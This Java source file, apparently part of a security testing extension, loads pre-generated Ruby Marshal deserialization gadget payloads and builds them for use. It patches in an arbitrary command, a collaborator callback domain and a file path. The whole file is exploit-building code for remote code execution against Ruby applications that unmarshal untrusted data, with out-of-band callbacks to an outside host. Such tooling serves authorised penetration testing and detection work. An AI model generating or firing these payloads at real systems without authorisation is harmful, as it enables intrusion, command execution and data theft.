package com.b3xal.headeranalyzer.deser;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.Map;

/**
 * Loads pre-generated Ruby Marshal gadget payloads from resources.
 * Each payload has a placeholder "COLLABORATOR" that gets replaced with the actual domain + command.
 */
public final class RubyMarshalStore {
    private RubyMarshalStore() {}

    private static volatile Map<String, String> payloadCache;
    private static volatile Map<String, String> commandCache;

    public record PayloadInfo(String base64Payload, String templateCommand) {}

    /** Load all pre-generated Ruby payloads (name → PayloadInfo with base64 + template command) */
    public static Map<String, PayloadInfo> loadPayloadsWithCommands() {
        if (payloadCache != null && commandCache != null) {
            Map<String, PayloadInfo> result = new LinkedHashMap<>();
            for (String name : payloadCache.keySet()) {
                result.put(name, new PayloadInfo(payloadCache.get(name), commandCache.get(name)));
            }
            return result;
        }

        Map<String, String> payloads = new LinkedHashMap<>();
        Map<String, String> commands = new LinkedHashMap<>();
        try (var in = RubyMarshalStore.class.getResourceAsStream(
                "/com/b3xal/headeranalyzer/deser/ruby/payloads.tsv");
             var reader = new BufferedReader(new InputStreamReader(in, StandardCharsets.UTF_8))) {

            String line;
            int lineNo = 0;
            while ((line = reader.readLine()) != null) {
                lineNo++;
                if (lineNo == 1) continue; // Skip header

                String[] parts = line.split("\t");
                if (parts.length >= 3) {
                    String name = parts[0].trim();
                    String command = parts[1].trim();
                    String base64Payload = parts[2].trim();
                    payloads.put(name, base64Payload);
                    commands.put(name, command);
                }
            }
        } catch (IOException ex) {
            throw new RuntimeException("Failed to load Ruby payloads from resources", ex);
        }

        payloadCache = payloads;
        commandCache = commands;

        Map<String, PayloadInfo> result = new LinkedHashMap<>();
        for (String name : payloads.keySet()) {
            result.put(name, new PayloadInfo(payloads.get(name), commands.get(name)));
        }
        return result;
    }

    /** Load all pre-generated Ruby payloads (name → base64 payload with COLLABORATOR placeholder) */
    public static Map<String, String> loadPayloads() {
        Map<String, PayloadInfo> withCommands = loadPayloadsWithCommands();
        Map<String, String> result = new LinkedHashMap<>();
        for (String name : withCommands.keySet()) {
            result.put(name, withCommands.get(name).base64Payload());
        }
        return result;
    }

    /** Get available Ruby gadget names */
    public static java.util.List<String> chainNames() {
        return new java.util.ArrayList<>(loadPayloads().keySet());
    }

    /** Build payload: patch command (if needed), then replace COLLABORATOR + FILE_PATH placeholders */
    public static byte[] build(String chainName, String collaboratorDomain, String filePath, String command) {
        Map<String, PayloadInfo> payloadsWithCommands = loadPayloadsWithCommands();
        PayloadInfo info = payloadsWithCommands.get(chainName);

        if (info == null) {
            throw new IllegalArgumentException("Unknown Ruby chain: " + chainName);
        }

        // Decode base64 → bytes
        byte[] payloadBytes = Base64.getDecoder().decode(info.base64Payload());

        // Step 1: Patch command if provided and needed (not test_mode)
        if (command != null && !command.isEmpty() && !"test_mode".equals(chainName)) {
            String templateCmd = info.templateCommand();
            if (templateCmd != null && !templateCmd.isEmpty()) {
                byte[] patched = RubyMarshalPatcher.patch(payloadBytes, templateCmd, command);
                if (patched != null) {
                    payloadBytes = patched;
                }
                // If patching fails, fall back to the template command as-is (silent, no console spam).
            }
        }

        // Step 2: Replace COLLABORATOR placeholder (70 chars)
        byte[] collabPlaceholder = "X_____________________________________________________________________".getBytes(StandardCharsets.UTF_8); // 70 chars
        String collabReplacement = collaboratorDomain + "/" + chainName;
        if (collabReplacement.length() < 70) {
            collabReplacement = collabReplacement + "_".repeat(70 - collabReplacement.length());
        } else if (collabReplacement.length() > 70) {
            collabReplacement = collabReplacement.substring(0, 70);
        }
        byte[] collabReplacementBytes = collabReplacement.getBytes(StandardCharsets.UTF_8);
        int collabIdx = indexOf(payloadBytes, collabPlaceholder);
        if (collabIdx >= 0) {
            System.arraycopy(collabReplacementBytes, 0, payloadBytes, collabIdx, collabReplacementBytes.length);
        }

        // Step 3: Replace FILE_PATH placeholder (40 chars) if present and filePath provided
        if (filePath != null && !filePath.isEmpty()) {
            byte[] filePlaceholder = "Y_______________________________________".getBytes(StandardCharsets.UTF_8); // 40 chars
            String fileReplacement = filePath;
            if (fileReplacement.length() < 40) {
                fileReplacement = fileReplacement + "_".repeat(40 - fileReplacement.length());
            } else if (fileReplacement.length() > 40) {
                fileReplacement = fileReplacement.substring(0, 40);
            }
            byte[] fileReplacementBytes = fileReplacement.getBytes(StandardCharsets.UTF_8);
            int fileIdx = indexOf(payloadBytes, filePlaceholder);
            if (fileIdx >= 0) {
                System.arraycopy(fileReplacementBytes, 0, payloadBytes, fileIdx, fileReplacementBytes.length);
            }
        }

        return payloadBytes;
    }

    /** Backward-compat overload without command */
    public static byte[] build(String chainName, String collaboratorDomain, String filePath) {
        return build(chainName, collaboratorDomain, filePath, "");
    }

    /** Find byte array in another byte array */
    private static int indexOf(byte[] haystack, byte[] needle) {
        for (int i = 0; i <= haystack.length - needle.length; i++) {
            boolean match = true;
            for (int j = 0; j < needle.length; j++) {
                if (haystack[i + j] != needle[j]) {
                    match = false;
                    break;
                }
            }
            if (match) return i;
        }
        return -1;
    }
}
